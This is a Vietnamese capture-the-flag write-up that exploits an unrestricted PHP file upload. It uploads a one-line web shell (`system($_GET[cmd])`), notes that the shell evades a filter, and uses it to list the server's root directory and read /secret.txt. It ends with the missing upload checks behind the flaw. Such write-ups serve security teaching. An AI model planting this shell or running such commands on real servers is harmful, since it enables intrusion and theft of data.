# Đề bài

Cho trang web và tìm flag

<img width="855" height="600" alt="image" src="https://github.com/user-attachments/assets/c16e11ac-0d39-4a7b-b18c-7c4dd220f5c8" />

Ta sẽ upload các file .php để server chạy lệnh và trả về kết quả

<img width="687" height="342" alt="image" src="https://github.com/user-attachments/assets/8133ffb7-0ad8-48ee-a2a2-eed040509822" />

**File** `attack.php` :

```bash
<?php phpinfo(); ?>
```

Hàm `phpinfo()` hiển thị thông tin về môi trường PHP và cấu hình máy chủ đang thực thi nó.

<img width="1025" height="1290" alt="image" src="https://github.com/user-attachments/assets/18be58a6-6437-4d64-9ef8-0689d7668641" />

## Về phần code mã nguồn:

Dưới là phần giao diện HTML.

Trên là phần PHP xử lý file được tải lên:

<img width="2085" height="1255" alt="image" src="https://github.com/user-attachments/assets/7dc61d98-dd8f-452a-b9f1-644ffa6ccd52" />

Phần HTML chịu trách nhiệm nhận file từ người dùng, còn phần PHP chịu trách nhiệm lưu file đó vào hệ thống tệp của máy chủ.

Nhấn Submit, trình duyệt gửi một HTTP POST Request chứa dữ liệu của file đến máy chủ.

Do trường input được đặt tên là `file`, PHP sẽ nhận thông tin thông qua biến `$_FILES["file"]`.

## File này được lưu vào đâu?

phần đầu của `index.php`:

```bash
session_start();

if (!isset($_SESSION['dir'])) {
    $_SESSION['dir'] = 'upload/' . session_id();
}

$dir = $_SESSION['dir'];

if (!file_exists($dir))
    mkdir($dir);
```

Đoạn code này tạo một thư mục riêng cho mỗi session của người dùng.

Ví dụ, giả sử Session ID là `abc123xyz`, khi đó:

```bash
$dir = "upload/abc123xyz";
```

Tiếp theo, chương trình thực hiện:

```bash
$file = $dir . "/" . $_FILES["file"]["name"];
```

Kết quả:

```bash
$file = "upload/abc123xyz/attack.php";
```

Sau đó, lệnh sau di chuyển file từ thư mục tạm sang thư mục đích:

```bash
move_uploaded_file($_FILES["file"]["tmp_name"], $file);
```
<img width="712" height="905" alt="image" src="https://github.com/user-attachments/assets/76bed3cc-de91-4aa4-8b69-93892da1b1e0" />

## Can thiệp thực thi lệnh trên server

Sau khi biết được web có phản ứng với file php nên ta bắt đầu đi sâu hơn. Up file:

```
<?php system($_GET[cmd]); ?>
```
Phân tích : $_GET['cmd'] : Lấy giá trị của tham số cmd trên URL , hàm system() dùng để thực thi lệnh trên hệ điều hành và in kết quả ra màn hinh

Nó có cảnh báo sai cú pháp nhưng vẫn chạy được vì đây là php cũ, và đặc biệt nó có thể lọt qua bộ lọc của WD chứ thêm 'cmd' sẽ bị xóa file. 

<img width="950" height="460" alt="Screenshot 2026-12-24 032056" src="https://github.com/user-attachments/assets/2ec3bd69-f645-4fce-8177-99dffab490a6" />

## Thực thi lệnh trên URL

`?cmd=ls+-la+/`: (xem thư mục gốc)

<img width="947" height="395" alt="image" src="https://github.com/user-attachments/assets/a6d8dc04-af73-49af-8665-3298b3a6eda5" />

Hiển thị nội dung file bằng lệnh `cat+/secret.txt` (dấu + đại diện cho khoảng trắng trên URL , %20 cũng thế)

<img width="755" height="310" alt="image" src="https://github.com/user-attachments/assets/f181ce44-cee0-482e-811a-7b73648c0831" />

## Bản chất của lỗ hổng bài này:

Không thực hiện các bước kiểm tra quan trọng như:

- Kiểm tra phần mở rộng của file.
  
- Kiểm tra nội dung thực tế của file.
  
- Kiểm tra loại file được phép tải lên.

- Ngăn thực thi mã PHP trong thư mục upload.

- Lưu file bên ngoài thư mục phục vụ website.

=> Đây là lỗ hổng **Unrestricted File Upload (tải tệp lên không có kiểm soát) và máy chủ có thể thực thi mã PHP do t tải lên.**

Có bắt buộc phải up file php để thực thi code không:

  * PHP hoạt đông theo cơ chế: Web server nhạn req file .php -> chuyển cho php interpreter -> thực thi trực tiếp file đó. Do đó chỉ cần đặt file .php vào thư mục web root là nó chạy
  * Không phải cứ server cấu tạo bằng ngôn ngữ gì mà upload đuôi . ngôn ngữ ấy


